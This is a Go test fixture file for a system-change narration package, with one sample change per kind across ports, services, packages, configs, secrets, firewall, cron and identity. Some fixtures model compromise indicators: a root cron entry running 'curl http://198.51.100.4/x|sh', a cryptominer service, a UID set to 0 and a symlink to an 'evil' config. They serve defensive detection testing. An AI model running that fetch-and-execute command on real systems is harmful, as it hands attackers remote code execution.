package narrate

import "github.com/rewind-project/rewind/internal/model"

// goldenFixtures returns one representative model.Change per
// ChangeKind, shaped like what the real collectors and differ would
// actually produce. TestGolden renders each through Render and
// compares the result against a committed golden file named after the
// kind, so a reviewer can read the golden files directly and judge the
// writing without reading this file at all.
//
// Severity and Reversibility are deliberately left zero here: the test
// computes them through model.Resolve, the one place either is
// decided, rather than hand-duplicating the taxonomy.
func goldenFixtures() []model.Change {
	return []model.Change{
		// --- Ports ---
		{
			Kind: model.KindPortOpenedPublic, Facet: model.FacetPorts,
			Subject: "port:tcp:0.0.0.0:6379", Display: "redis-server on tcp/6379 (0.0.0.0)",
			After: model.Attrs{"proto": "tcp", "port": "6379", "address": "0.0.0.0", "process": "redis-server", "bind_class": "public"},
		},
		{
			Kind: model.KindPortOpenedPrivate, Facet: model.FacetPorts,
			Subject: "port:tcp:10.0.0.5:5432", Display: "postgres on tcp/5432 (10.0.0.5)",
			After: model.Attrs{"proto": "tcp", "port": "5432", "address": "10.0.0.5", "process": "postgres", "bind_class": "private"},
		},
		{
			Kind: model.KindPortOpenedLoopback, Facet: model.FacetPorts,
			Subject: "port:tcp:127.0.0.1:9000", Display: "php-fpm on tcp/9000 (127.0.0.1)",
			After: model.Attrs{"proto": "tcp", "port": "9000", "address": "127.0.0.1", "process": "php-fpm", "bind_class": "loopback"},
		},
		{
			Kind: model.KindPortClosed, Facet: model.FacetPorts,
			Subject: "port:tcp:0.0.0.0:8080", Display: "nginx on tcp/8080 (0.0.0.0)",
			Before: model.Attrs{"proto": "tcp", "port": "8080", "address": "0.0.0.0", "process": "nginx", "bind_class": "public"},
		},
		{
			Kind: model.KindPortProcessChanged, Facet: model.FacetPorts,
			Subject: "port:tcp:0.0.0.0:443", Display: "caddy on tcp/443 (0.0.0.0)",
			Before: model.Attrs{"proto": "tcp", "port": "443", "address": "0.0.0.0", "process": "nginx", "bind_class": "public"},
			After:  model.Attrs{"proto": "tcp", "port": "443", "address": "0.0.0.0", "process": "caddy", "bind_class": "public"},
		},

		// --- Services ---
		{
			Kind: model.KindServiceAdded, Facet: model.FacetServices,
			Subject: "unit:cryptominer.service", Display: "cryptominer.service",
			After: model.Attrs{"load": "loaded", "active": "active", "sub": "running", "enabled": "enabled"},
		},
		{
			Kind: model.KindServiceRemoved, Facet: model.FacetServices,
			Subject: "unit:legacy-agent.service", Display: "legacy-agent.service",
			Before: model.Attrs{"load": "loaded", "active": "active", "sub": "running", "enabled": "enabled"},
		},
		{
			Kind: model.KindServiceStarted, Facet: model.FacetServices,
			Subject: "unit:nginx.service", Display: "nginx.service",
			Before: model.Attrs{"load": "loaded", "active": "inactive", "sub": "dead", "enabled": "enabled"},
			After:  model.Attrs{"load": "loaded", "active": "active", "sub": "running", "enabled": "enabled"},
		},
		{
			Kind: model.KindServiceStopped, Facet: model.FacetServices,
			Subject: "unit:nginx.service", Display: "nginx.service",
			Before: model.Attrs{"load": "loaded", "active": "active", "sub": "running", "enabled": "enabled"},
			After:  model.Attrs{"load": "loaded", "active": "inactive", "sub": "dead", "enabled": "enabled"},
		},
		{
			Kind: model.KindServiceFailed, Facet: model.FacetServices,
			Subject: "unit:app.service", Display: "app.service",
			Before: model.Attrs{"load": "loaded", "active": "active", "sub": "running", "enabled": "enabled"},
			After:  model.Attrs{"load": "loaded", "active": "failed", "sub": "failed", "enabled": "enabled"},
		},
		{
			Kind: model.KindServiceEnabled, Facet: model.FacetServices,
			Subject: "unit:nginx.service", Display: "nginx.service",
			Before: model.Attrs{"load": "loaded", "active": "active", "sub": "running", "enabled": "disabled"},
			After:  model.Attrs{"load": "loaded", "active": "active", "sub": "running", "enabled": "enabled"},
		},
		{
			Kind: model.KindServiceDisabled, Facet: model.FacetServices,
			Subject: "unit:nginx.service", Display: "nginx.service",
			Before: model.Attrs{"load": "loaded", "active": "active", "sub": "running", "enabled": "enabled"},
			After:  model.Attrs{"load": "loaded", "active": "active", "sub": "running", "enabled": "disabled"},
		},
		{
			Kind: model.KindServiceMasked, Facet: model.FacetServices,
			Subject: "unit:auditd.service", Display: "auditd.service",
			Before: model.Attrs{"load": "loaded", "active": "active", "sub": "running", "enabled": "enabled"},
			After:  model.Attrs{"load": "masked", "active": "inactive", "sub": "dead", "enabled": "masked"},
		},
		{
			Kind: model.KindServiceUnmasked, Facet: model.FacetServices,
			Subject: "unit:auditd.service", Display: "auditd.service",
			Before: model.Attrs{"load": "masked", "active": "inactive", "sub": "dead", "enabled": "masked"},
			After:  model.Attrs{"load": "loaded", "active": "inactive", "sub": "dead", "enabled": "enabled"},
		},
		{
			Kind: model.KindServiceEnablementChanged, Facet: model.FacetServices,
			Subject: "unit:app.service", Display: "app.service",
			Before: model.Attrs{"load": "loaded", "active": "active", "sub": "running", "enabled": "static"},
			After:  model.Attrs{"load": "loaded", "active": "active", "sub": "running", "enabled": "indirect"},
		},
		{
			Kind: model.KindServiceUnitChanged, Facet: model.FacetServices,
			Subject: "unit:nginx.service", Display: "nginx.service",
			Before: model.Attrs{"load": "loaded", "active": "active", "sub": "running", "enabled": "enabled"},
			After:  model.Attrs{"load": "not-found", "active": "inactive", "sub": "dead", "enabled": "enabled"},
		},

		// --- Packages ---
		{
			Kind: model.KindPackageInstalled, Facet: model.FacetPackages,
			Subject: "pkg:dpkg:redis-tools", Display: "redis-tools 5:7.0.15-1",
			After: model.Attrs{"source": "dpkg", "version": "5:7.0.15-1", "status": "install ok installed"},
		},
		{
			Kind: model.KindPackageRemoved, Facet: model.FacetPackages,
			Subject: "pkg:dpkg:telnetd", Display: "telnetd 0.17-41.2",
			Before: model.Attrs{"source": "dpkg", "version": "0.17-41.2", "status": "install ok installed"},
		},
		{
			Kind: model.KindPackageUpgraded, Facet: model.FacetPackages,
			Subject: "pkg:dpkg:openssl", Display: "openssl 3.0.2-0ubuntu1.15",
			Before: model.Attrs{"source": "dpkg", "version": "3.0.2-0ubuntu1.10", "status": "install ok installed"},
			After:  model.Attrs{"source": "dpkg", "version": "3.0.2-0ubuntu1.15", "status": "install ok installed"},
		},
		{
			Kind: model.KindPackageDowngraded, Facet: model.FacetPackages,
			Subject: "pkg:dpkg:openssl", Display: "openssl 3.0.2-0ubuntu1.10",
			Before: model.Attrs{"source": "dpkg", "version": "3.0.2-0ubuntu1.15", "status": "install ok installed"},
			After:  model.Attrs{"source": "dpkg", "version": "3.0.2-0ubuntu1.10", "status": "install ok installed"},
		},
		{
			Kind: model.KindPackageVersionChanged, Facet: model.FacetPackages,
			Subject: "pkg:flatpak:org.mozilla.firefox", Display: "org.mozilla.firefox 128.0",
			Before: model.Attrs{"source": "flatpak", "version": "128.0", "branch": "stable", "origin": "flathub"},
			After:  model.Attrs{"source": "flatpak", "version": "128.0", "branch": "stable", "origin": "flathub-beta"},
		},
		{
			Kind: model.KindPackageStatusChanged, Facet: model.FacetPackages,
			Subject: "pkg:dpkg:vim", Display: "vim 2:9.0.1378-2",
			Before: model.Attrs{"source": "dpkg", "version": "2:9.0.1378-2", "status": "install ok installed"},
			After:  model.Attrs{"source": "dpkg", "version": "2:9.0.1378-2", "status": "hold ok installed"},
		},

		// --- Configs ---
		{
			Kind: model.KindConfigCreated, Facet: model.FacetConfigs,
			Subject: "config:file:/etc/nginx/conf.d/app.conf", Display: "/etc/nginx/conf.d/app.conf",
			After: model.Attrs{"type": "file", "mode": "0644", "uid": "0", "gid": "0", "size": "512", model.AttrSHA256: "a1b2c3", model.AttrStorage: model.StorageContent, "redacted_lines": "0"},
		},
		{
			Kind: model.KindConfigModified, Facet: model.FacetConfigs,
			Subject: "config:file:/etc/nginx/nginx.conf", Display: "/etc/nginx/nginx.conf",
			Before: model.Attrs{"type": "file", "mode": "0644", "uid": "0", "gid": "0", "size": "2048", model.AttrSHA256: "aaa111", model.AttrStorage: model.StorageContent, "redacted_lines": "0"},
			After:  model.Attrs{"type": "file", "mode": "0644", "uid": "0", "gid": "0", "size": "2101", model.AttrSHA256: "bbb222", model.AttrStorage: model.StorageContent, "redacted_lines": "0"},
		},
		{
			Kind: model.KindConfigDeleted, Facet: model.FacetConfigs,
			Subject: "config:file:/etc/cron.d/backup", Display: "/etc/cron.d/backup",
			Before: model.Attrs{"type": "file", "mode": "0644", "uid": "0", "gid": "0", "size": "128", model.AttrSHA256: "ccc333", model.AttrStorage: model.StorageContent, "redacted_lines": "0"},
		},
		{
			Kind: model.KindConfigPermissionsChanged, Facet: model.FacetConfigs,
			Subject: "config:file:/etc/ssh/sshd_config", Display: "/etc/ssh/sshd_config",
			Before: model.Attrs{"type": "file", "mode": "0600", "uid": "0", "gid": "0", "size": "3300", model.AttrSHA256: "ddd444", model.AttrStorage: model.StorageContent, "redacted_lines": "0"},
			After:  model.Attrs{"type": "file", "mode": "0644", "uid": "0", "gid": "0", "size": "3300", model.AttrSHA256: "ddd444", model.AttrStorage: model.StorageContent, "redacted_lines": "0"},
		},
		{
			Kind: model.KindConfigTypeChanged, Facet: model.FacetConfigs,
			Subject: "config:file:/etc/resolv.conf", Display: "/etc/resolv.conf",
			Before: model.Attrs{"type": "file", "mode": "0644", "uid": "0", "gid": "0", "size": "120", model.AttrSHA256: "eee555", model.AttrStorage: model.StorageContent, "redacted_lines": "0"},
			After:  model.Attrs{"type": "symlink", "mode": "0777", "uid": "0", "gid": "0", "size": "0", model.AttrSHA256: "", model.AttrStorage: model.StorageNone, "target": "/tmp/resolv.conf"},
		},
		{
			Kind: model.KindConfigSymlinkTargetChange, Facet: model.FacetConfigs,
			Subject: "config:file:/etc/nginx/sites-enabled/default", Display: "/etc/nginx/sites-enabled/default",
			Before: model.Attrs{"type": "symlink", "target": "/etc/nginx/sites-available/default", model.AttrStorage: model.StorageNone},
			After:  model.Attrs{"type": "symlink", "target": "/tmp/evil-nginx.conf", model.AttrStorage: model.StorageNone},
		},

		// --- Secrets ---
		{
			Kind: model.KindSecretKeyAdded, Facet: model.FacetConfigs,
			Subject: "config:secret:/etc/app/.env:API_KEY", Display: "API_KEY in /etc/app/.env",
			After: model.Attrs{"path": "/etc/app/.env", "key": "API_KEY", "value_sha256": "f00dabcd1234", "occurrences": "1"},
		},
		{
			Kind: model.KindSecretKeyRemoved, Facet: model.FacetConfigs,
			Subject: "config:secret:/etc/app/.env:LEGACY_TOKEN", Display: "LEGACY_TOKEN in /etc/app/.env",
			Before: model.Attrs{"path": "/etc/app/.env", "key": "LEGACY_TOKEN", "value_sha256": "1234abcdf00d", "occurrences": "1"},
		},
		{
			Kind: model.KindSecretValueChanged, Facet: model.FacetConfigs,
			Subject: "config:secret:/etc/app/.env:DB_PASSWORD", Display: "DB_PASSWORD in /etc/app/.env",
			Before: model.Attrs{"path": "/etc/app/.env", "key": "DB_PASSWORD", "value_sha256": "aaaa1111", "occurrences": "1"},
			After:  model.Attrs{"path": "/etc/app/.env", "key": "DB_PASSWORD", "value_sha256": "bbbb2222", "occurrences": "1"},
		},

		// --- Firewall ---
		{
			Kind: model.KindFirewallRuleAdded, Facet: model.FacetFirewall,
			Subject: "fw:ufw:1", Display: "ALLOW IN Anywhere on eth0 to 0.0.0.0/0 port 22 proto tcp",
			After: model.Attrs{"rule": "ALLOW IN Anywhere on eth0 to 0.0.0.0/0 port 22 proto tcp"},
		},
		{
			Kind: model.KindFirewallRuleRemoved, Facet: model.FacetFirewall,
			Subject: "fw:ufw:3", Display: "DENY IN Anywhere to 0.0.0.0/0 port 23 proto tcp",
			Before: model.Attrs{"rule": "DENY IN Anywhere to 0.0.0.0/0 port 23 proto tcp"},
		},
		{
			Kind: model.KindFirewallRulesReordered, Facet: model.FacetFirewall,
			Subject: "fw:nft:filter:INPUT:2", Display: "filter INPUT",
			Before: model.Attrs{"table": "filter", "chain": "INPUT", "rule": "tcp dport 22 accept"},
			After:  model.Attrs{"table": "filter", "chain": "INPUT", "rule": "tcp dport 22 accept"},
		},
		{
			Kind: model.KindFirewallBackendChanged, Facet: model.FacetFirewall,
			Subject: "fw:backend", Display: "firewall backend iptables to nft",
			Before: model.Attrs{"backend": "iptables"},
			After:  model.Attrs{"backend": "nft"},
		},
		{
			Kind: model.KindFirewallFlushed, Facet: model.FacetFirewall,
			Subject: "fw:backend", Display: "the iptables firewall",
			Before: model.Attrs{"rule_count": "42"},
			After:  model.Attrs{"rule_count": "0"},
		},
		{
			Kind: model.KindFirewallRulesetChanged, Facet: model.FacetFirewall,
			Subject: "fw:raw:nft", Display: "the nft ruleset",
			Before: model.Attrs{"backend": "nft", "raw": "table inet filter { ... old ... }"},
			After:  model.Attrs{"backend": "nft", "raw": "table inet filter { ... new ... }"},
		},
		{
			Kind: model.KindFirewallPolicyChanged, Facet: model.FacetFirewall,
			Subject: "fw:policy:iptables:filter:INPUT", Display: "filter INPUT default policy drop to accept",
			Before: model.Attrs{"table": "filter", "chain": "INPUT", "policy": "drop"},
			After:  model.Attrs{"table": "filter", "chain": "INPUT", "policy": "accept"},
		},

		// --- Cron ---
		{
			Kind: model.KindCronAdded, Facet: model.FacetCron,
			Subject: "cron:system:3", Display: "* * * * * as root in /etc/crontab: curl http://198.51.100.4/x|sh",
			After: model.Attrs{"file": "/etc/crontab", "user": "root", "schedule": "* * * * *", "command": "curl http://198.51.100.4/x|sh"},
		},
		{
			Kind: model.KindCronRemoved, Facet: model.FacetCron,
			Subject: "cron:user:www-data:2", Display: "0 3 * * * as www-data: /usr/local/bin/backup.sh",
			Before: model.Attrs{"user": "www-data", "schedule": "0 3 * * *", "command": "/usr/local/bin/backup.sh"},
		},
		{
			Kind: model.KindCronModified, Facet: model.FacetCron,
			Subject: "cron:system:5", Display: "*/5 * * * * as root in /etc/crontab: /usr/local/bin/sync.sh --fast",
			Before: model.Attrs{"file": "/etc/crontab", "user": "root", "schedule": "0 * * * *", "command": "/usr/local/bin/sync.sh"},
			After:  model.Attrs{"file": "/etc/crontab", "user": "root", "schedule": "*/5 * * * *", "command": "/usr/local/bin/sync.sh --fast"},
		},

		// --- Identity ---
		{
			Kind: model.KindIdentityUserAdded, Facet: model.FacetIdentity,
			Subject: "identity:user:deploy", Display: "deploy",
			After: model.Attrs{"uid": "1001", "gid": "1001", "shell": "/bin/bash", "home": "/home/deploy"},
		},
		{
			Kind: model.KindIdentitySystemUserAdded, Facet: model.FacetIdentity,
			Subject: "identity:user:_measurement", Display: "_measurement",
			After: model.Attrs{"uid": "998", "gid": "998", "shell": "/usr/sbin/nologin", "home": "/nonexistent"},
		},
		{
			Kind: model.KindIdentityUserRemoved, Facet: model.FacetIdentity,
			Subject: "identity:user:olduser", Display: "olduser",
			Before: model.Attrs{"uid": "1002", "gid": "1002", "shell": "/bin/bash", "home": "/home/olduser"},
		},
		{
			Kind: model.KindIdentityUIDChanged, Facet: model.FacetIdentity,
			Subject: "identity:user:deploy", Display: "deploy",
			Before: model.Attrs{"uid": "1001", "gid": "1001", "shell": "/bin/bash", "home": "/home/deploy"},
			After:  model.Attrs{"uid": "0", "gid": "1001", "shell": "/bin/bash", "home": "/home/deploy"},
		},
		{
			Kind: model.KindIdentityGIDChanged, Facet: model.FacetIdentity,
			Subject: "identity:user:deploy", Display: "deploy",
			Before: model.Attrs{"uid": "1001", "gid": "1001", "shell": "/bin/bash", "home": "/home/deploy"},
			After:  model.Attrs{"uid": "1001", "gid": "0", "shell": "/bin/bash", "home": "/home/deploy"},
		},
		{
			Kind: model.KindIdentityHomeChanged, Facet: model.FacetIdentity,
			Subject: "identity:user:deploy", Display: "deploy",
			Before: model.Attrs{"uid": "1001", "gid": "1001", "shell": "/bin/bash", "home": "/home/deploy"},
			After:  model.Attrs{"uid": "1001", "gid": "1001", "shell": "/bin/bash", "home": "/root"},
		},
		{
			Kind: model.KindIdentityShellChanged, Facet: model.FacetIdentity,
			Subject: "identity:user:deploy", Display: "deploy",
			Before: model.Attrs{"uid": "1001", "gid": "1001", "shell": "/bin/bash", "home": "/home/deploy"},
			After:  model.Attrs{"uid": "1001", "gid": "1001", "shell": "/usr/bin/zsh", "home": "/home/deploy"},
		},
		{
			Kind: model.KindIdentityLoginEnabled, Facet: model.FacetIdentity,
			Subject: "identity:user:daemon", Display: "daemon",
			Before: model.Attrs{"uid": "1", "gid": "1", "shell": "/usr/sbin/nologin", "home": "/nonexistent"},
			After:  model.Attrs{"uid": "1", "gid": "1", "shell": "/bin/bash", "home": "/nonexistent"},
		},
		{
			Kind: model.KindIdentityLoginDisabled, Facet: model.FacetIdentity,
			Subject: "identity:user:deploy", Display: "deploy",
			Before: model.Attrs{"uid": "1001", "gid": "1001", "shell": "/bin/bash", "home": "/home/deploy"},
			After:  model.Attrs{"uid": "1001", "gid": "1001", "shell": "/usr/sbin/nologin", "home": "/home/deploy"},
		},
		{
			Kind: model.KindIdentityGroupAdded, Facet: model.FacetIdentity,
			Subject: "identity:group:deploy", Display: "deploy",
			After: model.Attrs{"gid": "1001", "members": "deploy,ci"},
		},
		{
			Kind: model.KindIdentityGroupRemoved, Facet: model.FacetIdentity,
			Subject: "identity:group:oldteam", Display: "oldteam",
			Before: model.Attrs{"gid": "1050", "members": "alice,bob"},
		},
		{
			Kind: model.KindIdentityGroupMembersChanged, Facet: model.FacetIdentity,
			Subject: "identity:group:sudo", Display: "sudo",
			Before: model.Attrs{"gid": "27", "members": "root,alice"},
			After:  model.Attrs{"gid": "27", "members": "root,alice,mallory"},
		},
		{
			Kind: model.KindIdentityGroupGIDChanged, Facet: model.FacetIdentity,
			Subject: "identity:group:deploy", Display: "deploy",
			Before: model.Attrs{"gid": "1001", "members": "deploy"},
			After:  model.Attrs{"gid": "1050", "members": "deploy"},
		},
		{
			Kind: model.KindIdentitySudoerAdded, Facet: model.FacetIdentity,
			Subject: "identity:sudoers:/etc/sudoers.d/deploy", Display: "/etc/sudoers.d/deploy",
			After: model.Attrs{"storage": "metadata", "sha256": "s1s1s1", "redacted_lines": "0"},
		},
		{
			Kind: model.KindIdentitySudoerModified, Facet: model.FacetIdentity,
			Subject: "identity:sudoers:/etc/sudoers", Display: "/etc/sudoers",
			Before: model.Attrs{"storage": "metadata", "sha256": "s2s2s2", "redacted_lines": "0"},
			After:  model.Attrs{"storage": "metadata", "sha256": "s3s3s3", "redacted_lines": "0"},
		},
		{
			Kind: model.KindIdentitySudoerRemoved, Facet: model.FacetIdentity,
			Subject: "identity:sudoers:/etc/sudoers.d/backup", Display: "/etc/sudoers.d/backup",
			Before: model.Attrs{"storage": "metadata", "sha256": "s4s4s4", "redacted_lines": "0"},
		},
		{
			Kind: model.KindIdentitySSHKeyAdded, Facet: model.FacetIdentity,
			Subject: "identity:sshkey:root:ssh-ed25519:SHA256:abc123", Display: "ssh-ed25519 key SHA256:abc123 for root",
			After: model.Attrs{"user": "root", "keytype": "ssh-ed25519", "fingerprint": "SHA256:abc123"},
		},
		{
			Kind: model.KindIdentitySSHKeyRemoved, Facet: model.FacetIdentity,
			Subject: "identity:sshkey:deploy:ssh-rsa:SHA256:def456", Display: "ssh-rsa key SHA256:def456 for deploy",
			Before: model.Attrs{"user": "deploy", "keytype": "ssh-rsa", "fingerprint": "SHA256:def456"},
		},
	}
}
